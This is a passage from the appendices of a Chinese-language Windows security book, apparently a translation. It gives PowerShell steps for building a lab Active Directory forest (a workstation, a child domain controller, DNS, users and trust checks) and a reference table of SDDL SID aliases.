PS> Add-ADGroupMember -Identity 'Local Resource' -Members 'alice'
PS> New-ADGroup -Name 'Universal Group' -GroupScope Universal
PS> Add-ADGroupMember -Identity 'Universal Group' -Members 'bob'
PS> New-ADGroup -Name 'Global Group' -GroupScope Global
PS> Add-ADGroupMember -Identity 'Global Group' -Members 'alice','bob'
```


*Listing A-7: 配置域密码策略并添加用户和组*

首先，我们设置域的密码策略，以防止密码过期 ❶。没有什么比几个月后回到虚拟机时面临更改密码（而您很快就会忘记）更糟糕的了。

> 注意
>
> *尽管新域的默认密码过期时间为 42 天，但 Microsoft 不再建议启用强制密码过期。这是因为频繁要求用户更改密码可能弊大于利，会鼓励他们使用简单密码，以免忘记。*

然后，我们创建两个域用户 *alice* 和 *bob*，并为每个用户分配密码 ❷。我们还会为每个用户设置一些 Active Directory 属性：具体来说，是他们的姓名和国家。我在 Table A-2 中总结了要指定的值。当然，您可以将名称和值设置为任何您偏好的内容。

| 用户名 | Given Name | Surname | 国家代码 | 密码      |
| :----- | :--------- | :------ | :------- | :-------- |
| alice  | Alice      | Bombas  | US       | Passw0rd1 |
| bob    | Bob        | Cordite | JP       | Passw0rd2 |

Listing A-7 中的最后一项任务是创建三个 Active Directory 组 ❸，每个组对应一种组作用域。我们还将两个用户分配到这些组的组合中。

### GRAPHITE 工作站

配置好域控制器后，我们现在可以设置一台工作站。运行 Listing A-8 中的脚本来创建虚拟机，就像我们处理 *PRIMARYDC* 时那样。




```
PS> New-TestVM -VmName "GRAPHITE" -InstallerImage "C:\iso\client.iso"
-VmDirectory "C:\vms"
PS> vmconnect localhost GRAPHITE
PS> Start-VM -VmName "GRAPHITE"
```


*Listing A-8: 创建并启动 GRAPHITE 虚拟机*

在这种情况下，您将使用 Windows 专业版或企业版的磁盘映像，而不是服务器安装版本。任何当前受支持的 Windows 10 或更高版本都足够。像平常一样继续进行安装，创建机器的用户名和密码。本书假设您使用用户名 *admin* 和密码 Passw0rd，但您可以选择任何您喜欢的用户名和密码。

Listing A-9 设置了网络，如 Listing A-4 所示。




```
PS> $index = (Get-NetAdapter).ifIndex
PS> New-NetIPAddress -InterfaceIndex $index -IPAddress 192.168.99.50
-PrefixLength 24 -DefaultGateway 192.168.99.1
PS> Set-DnsClientServerAddress -InterfaceIndex $index
-ServerAddresses 192.168.99.10
PS> Resolve-DnsName primarydc.mineral.local
Name                     Type   TTL   Section    IPAddress
----                     ----   ---   -------    ---------
primarydc.mineral.local  A      3600  Answer     192.168.99.10

PS> Rename-Computer -NewName "GRAPHITE" -Restart
```


*Listing A-9: 设置域 DNS 服务器并检查其解析*

这里唯一的区别是我们将 DNS 服务器配置为使用我们在域控制器上安装的 192.168.99.10。您可以通过尝试解析 *primarydc.mineral.local* 服务器地址来验证 DNS 服务器是否正常工作。您还应该能够解析互联网域名，因为域控制器会转发请求。

同样，一旦您配置好此网络，您需要确保在必要时激活您的 Windows 安装并下载任何更新。如果需要，您可以在继续之前将工作站重命名为您选择的名称。

在 Listing A-10 中，我们将工作站加入域。




```
PS> $creds = Get-Credential
PS> Add-Computer -DomainName mineral.local -Credential $creds
WARNING: The changes will take effect after you restart the computer GRAPHITE.

PS> Add-LocalGroupMember -Group 'Administrators' -Member 'MINERAL\alice'
PS> Restart-Computer
```


*Listing A-10: 将 GRAPHITE 工作站加入域*

首先需要提供域中用户的凭据。该用户不需要是域管理员；普通域用户即可。例如，在 `Get-Credential` 弹出的凭据对话框中，明确输入 `MINERAL\alice` 及其密码，避免与 GRAPHITE 上的本地 `alice` 账户混淆。

接下来，我们调用 Add-Computer 命令，使用用户的凭据将工作站加入 *MINERAL* 域。如果成功，它会打印一条警告，提示您重启计算机。但是，请先不要重启；您首先需要使用 Add-LocalGroupMember 命令将域用户（如 *alice*）添加到本地 *Administrators* 组。如果您不执行此步骤，之后您将不得不使用域管理员或原始本地管理员帐户来认证工作站。将用户添加到该组允许您以该用户身份认证并成为本地管理员。完成后，您可以重启。

这就是设置工作站的全部内容。您可以通过域控制器上的组策略配置工作站的其余设置。一旦工作站重启，您应该能够以任何域用户的身份进行认证。

### SALESDC 服务器

*SALESDC* 虚拟机是一台Windows服务器，作为林内*sales.mineral.local*域的域控制器。设置此机器（或其兄弟机器*ENGDC*）是可选的：运行本书中的大多数示例并不需要多个域林。然而，它将允许您测试不同的行为。

Listing A-11 包含了与*PRIMARYDC*虚拟机相同的命令，但使用了不同的值。

```
PS> New-TestVM -VmName "SALESDC" -InstallerImage "C:\iso\server.iso"
-VmDirectory "C:\vms"
PS> vmconnect localhost SALESDC
PS> Start-VM -VmName "SALESDC"
```

*Listing A-11: 创建并启动* SALESDC *虚拟机*

按照常规安装过程进行，当提示输入*Administrator*用户的密码时，请设置为您喜欢的任何密码。在本书中，我假设将其设置为Passw0rd。

Listing A-12 使用*PRIMARYDC*上的DNS服务器配置虚拟机的网络。

```
PS> $index = (Get-NetAdapter).ifIndex
PS> New-NetIPAddress -InterfaceIndex $index -IPAddress 192.168.99.110
-PrefixLength 24 -DefaultGateway 192.168.99.1
PS> Set-DnsClientServerAddress -InterfaceIndex $index
-ServerAddresses 192.168.99.10
PS> Rename-Computer -NewName "SALESDC" -Restart
```

*Listing A-12: 设置* SALESDC *虚拟机网络*

在林中创建新域时，DNS客户端必须指向根域控制器，以便解析根域信息，这一点至关重要。重命名计算机后，您需要将服务器配置为*sales.mineral.local*域的域控制器。以管理员身份登录服务器，并运行Listing A-13中的命令。

```
PS> Install-WindowsFeature AD-Domain-Services
PS> Install-ADDSDomain -NewDomainName sales -ParentDomainName mineral.local
-NewDomainNetbiosName SALES -InstallDns -Credential (Get-Credential) -Force
SafeModeAdministratorPassword: ********
Confirm SafeModeAdministratorPassword: ********
```

*Listing A-13: 为子域安装和配置Active Directory域服务*

在这里，您首先像之前一样安装AD-Domain-Services功能，然后运行Install-ADDSDomain命令在现有林中创建新域。与根域一样，系统会提示您输入安全模式密码。您还必须指定根域中的管理员账户以建立信任关系。您可以使用现有的*MINERAL\Administrator*账户。

如果成功，服务器应重新启动。重启后，先在 SALESDC 的 DNS 服务中为林根域创建条件转发器，将 `mineral.local` 的查询转发到根域控制器；然后把 DNS 客户端首选地址设置为 SALESDC 自己的静态地址：

~~~
PS> Add-DnsServerConditionalForwarderZone -Name mineral.local -MasterServers 192.168.99.10 -ReplicationScope Domain
PS> $index = (Get-NetAdapter | Where-Object Status -eq 'Up').ifIndex
PS> Set-DnsClientServerAddress -InterfaceIndex $index -ServerAddresses 192.168.99.110
~~~

这样，SALESDC 可以直接解析 `sales.mineral.local`，并把 `mineral.local` 根域的查询转发给 PRIMARYDC。完成后，当您能够以 *SALES\Administrator* 用户身份重新认证时，可以使用 `Get-ADTrust` 验证信任关系，如 Listing A-14 所示。

```
PS> Get-ADTrust -Filter * | Select Target, Direction
Target            Direction
------            ---------
mineral.local     BiDirectional
```

*Listing A-14: 验证* SALES *域与根域之间的信任关系*

您应该看到根*mineral.local*域的单个条目。如果命令失败，请等待几分钟让所有服务启动，然后重试。

此时，您可以向*SALES*域添加自己的用户和组，这些用户和组将与根域分开，但由于配置了信任关系，用户应该能够跨域进行身份验证。您还可以使用为*GRAPHITE*概述的步骤安装自己的工作站，确保使用*SALESDS*的IP地址指定DNS服务器。

您还可以在林内创建单独的工程域，或任何您想要的其他内容。只需重复这些步骤，更改您分配的IP地址和名称。然后，您应该拥有一个基本的域和林配置，以便运行本书中的示例。

虽然我们已经为本书配置了您需要的所有系统，但如果您愿意，可以自由地进一步配置和自定义这些域。请记住，更改某些配置（如名称或密码）可能会改变您在本书示例中需要提供的输入。

## B. SDDL SID 别名映射

第5章 介绍了安全描述符定义语言（SDDL）格式，该格式用于将安全描述符表示为字符串，并给出了一些Windows为已知SDDL SID支持的双字符别名的示例。虽然Microsoft记录了SDDL格式的SID，但并未提供单一资源来列出所有简短的SID别名字符串。唯一可用的资源是Windows SDK中的 *sddl.h* 头文件。该头文件定义了程序员可用于操作SDDL格式字符串的Windows API，并提供了简短SID别名字符串的列表。

表 B-1 包含简短别名及其代表的名称和 SID。主体列表以 Windows 11（操作系统构建版本 22621）SDK 附带的 `sddl.h` 为基准；另外补入当前 Microsoft SID Strings 文档列出的 `HO`（User Mode Hardware Operators）和 `SH`（OpenSSH Users），以覆盖较新的 Windows 组件。不同 Windows/SDK 版本支持的别名可能不同，使用时应以目标系统的 `sddl.h` 和 Microsoft 文档为准。域主体名称字段中的 `DOMAIN` 应替换为目标域的 NetBIOS 名称；SID 字段中的 `DOMAIN_SID` 则应替换为相应账户域 SID 中标识该账户域的三个数字子颁发机构值，不能直接填入 DNS 域名。例如，若域 SID 为 `S-1-5-21-111-222-333`，则域管理员的 SID 为 `S-1-5-21-111-222-333-512`。

`LA` 和 `LG` 分别表示本地管理员账户和本地来宾账户，其 RID 为 500 和 501。这里的“本地”是相对于 SID 前缀所代表的账户数据库而言：若前缀是计算机的本地 SAM SID，它们表示该计算机的本地账户；若前缀是域 SID，则表示该域的内置 Administrator 或 Guest 账户。它们不是 `BA`（Builtin Administrators 组）或 `BG`（Builtin Guests 组）。完整别名说明可参阅 [Microsoft：SID Strings](https://learn.microsoft.com/en-us/windows/win32/secauthz/sid-strings)。

| SID 别名 | 名称                                                   | SDDL SID              |
| :-------- | :----------------------------------------------------- | :-------------------- |
| AA        | BUILTIN\访问控制协助操作员                            | S-1-5-32-579          |
| AC        | 应用程序包授权\所有应用程序包                          | S-1-15-2-1            |
| AN        | NT AUTHORITY\匿名登录                                  | S-1-5-7               |
| AO        | BUILTIN\账户操作员                                     | S-1-5-32-548          |
| AP        | DOMAIN\受保护用户                                       | S-1-5-21-DOMAIN_SID-525     |
| AS        | 认证机构断言的身份                                     | S-1-18-1              |
| AU        | NT AUTHORITY\已认证用户                               | S-1-5-11              |
| BA        | BUILTIN\管理员                                         | S-1-5-32-544          |
| BG        | BUILTIN\来宾                                           | S-1-5-32-546          |
| BO        | BUILTIN\备份操作员                                     | S-1-5-32-551          |
| BU        | BUILTIN\用户                                           | S-1-5-32-545          |
| CA        | DOMAIN\证书发布者                                       | S-1-5-21-DOMAIN_SID-517     |
| CD        | BUILTIN\证书服务 DCOM 访问                            | S-1-5-32-574          |
| CG        | 创建者组                                               | S-1-3-1               |
| CN        | DOMAIN\可克隆域控制器                                   | S-1-5-21-DOMAIN_SID-522     |
| CO        | 创建者所有者                                           | S-1-3-0               |
| CY        | BUILTIN\加密操作员                                     | S-1-5-32-569          |
| DA        | DOMAIN\域管理员                                         | S-1-5-21-DOMAIN_SID-512     |
| DC        | DOMAIN\域计算机                                         | S-1-5-21-DOMAIN_SID-515     |
| DD        | DOMAIN\域控制器                                         | S-1-5-21-DOMAIN_SID-516     |
| DG        | DOMAIN\域来宾                                           | S-1-5-21-DOMAIN_SID-514     |
| DU        | DOMAIN\域用户                                           | S-1-5-21-DOMAIN_SID-513     |
| EA        | DOMAIN\企业管理员                                       | S-1-5-21-DOMAIN_SID-519     |
| ED        | NT AUTHORITY\企业域控制器                             | S-1-5-9               |
| EK        | DOMAIN\企业密钥管理员                                   | S-1-5-21-DOMAIN_SID-527     |
| ER        | BUILTIN\事件日志读取器                                | S-1-5-32-573          |
| ES        | BUILTIN\RDS 端点服务器                                | S-1-5-32-576          |
| HA        | BUILTIN\Hyper-V 管理员                                | S-1-5-32-578          |
| HI        | 强制标签\高强制级别                                   | S-1-16-12288          |
| HO        | BUILTIN\User Mode Hardware Operators                   | S-1-5-32-584          |
| IS        | BUILTIN\IIS_IUSRS                                      | S-1-5-32-568          |
| IU        | NT AUTHORITY\交互式                                   | S-1-5-4               |
| KA        | DOMAIN\密钥管理员                                       | S-1-5-21-DOMAIN_SID-526     |
| LA        | 本地管理员账户                                           | S-1-5-21-DOMAIN_SID-500     |
| LG        | 本地来宾账户                                             | S-1-5-21-DOMAIN_SID-501     |
| LS        | NT AUTHORITY\本地服务                                 | S-1-5-19              |
| LU        | BUILTIN\性能日志用户                                  | S-1-5-32-559          |
| LW        | 强制标签\低强制级别                                   | S-1-16-4096           |
| ME        | 强制标签\中强制级别                                   | S-1-16-8192           |
| MP        | 强制标签\中加强制级别                                 | S-1-16-8448           |
| MS        | BUILTIN\RDS 管理服务器                                | S-1-5-32-577          |
| MU        | BUILTIN\性能监视器用户                                | S-1-5-32-558          |
| NO        | BUILTIN\网络配置操作员                                | S-1-5-32-556          |
| NS        | NT AUTHORITY\网络服务                                 | S-1-5-20              |
| NU        | NT AUTHORITY\网络                                     | S-1-5-2               |
| OW        | 所有者权限                                             | S-1-3-4               |
| PA        | DOMAIN\组策略创建者所有者                               | S-1-5-21-DOMAIN_SID-520     |
| PO        | BUILTIN\打印操作员                                    | S-1-5-32-550          |
| PS        | NT AUTHORITY\自身                                     | S-1-5-10              |
| PU        | BUILTIN\超级用户                                      | S-1-5-32-547          |
| RA        | BUILTIN\RDS 远程访问服务器                            | S-1-5-32-575          |
| RC        | NT AUTHORITY\受限                                     | S-1-5-12              |
| RD        | BUILTIN\远程桌面用户                                  | S-1-5-32-555          |
| RE        | BUILTIN\复制器                                        | S-1-5-32-552          |
| RM        | BUILTIN\远程管理用户                                  | S-1-5-32-580          |
| RO        | DOMAIN\企业只读域控制器                                 | S-1-5-21-DOMAIN_SID-498     |
| RS        | DOMAIN\RAS 和 IAS 服务器                                | S-1-5-21-DOMAIN_SID-553     |
| RU        | BUILTIN\预 Windows 2000 兼容访问                      | S-1-5-32-554          |
| SA        | DOMAIN\架构管理员                                       | S-1-5-21-DOMAIN_SID-518     |
| SH        | BUILTIN\OpenSSH Users                                   | S-1-5-32-585          |
| SI        | 强制标签\系统强制级别                                 | S-1-16-16384          |
| SO        | BUILTIN\服务器操作员                                  | S-1-5-32-549          |
| SS        | 服务断言的身份                                         | S-1-18-2              |
| SU        | NT AUTHORITY\服务                                     | S-1-5-6               |
| SY        | NT AUTHORITY\系统                                     | S-1-5-18              |
| UD        | NT AUTHORITY\用户模式驱动程序                         | S-1-5-84-0-0-0-0-0    |
| WD        | 所有人                                                 | S-1-1-0               |
| WR        | NT AUTHORITY\写受限                                   | S-1-5-33              |

**别名的适用范围：** 这些双字符值是 SDDL 语法中的 SID 别名，只能在支持 SDDL 的安全描述符字符串解析路径中使用。它们不是标准 SID 字符串的缩写形式。Win32 的 `ConvertStringSidToSid` 和 `ConvertSidToStringSid` 使用完整的 `S-1-...` 表示法，不接受或输出这些 SDDL 别名。若要把别名用于程序化访问检查，应先通过 SDDL 解析安全描述符，或在代码中使用对应的完整 SID。参见 [Microsoft：SID Strings](https://learn.microsoft.com/en-us/windows/win32/secauthz/sid-strings)。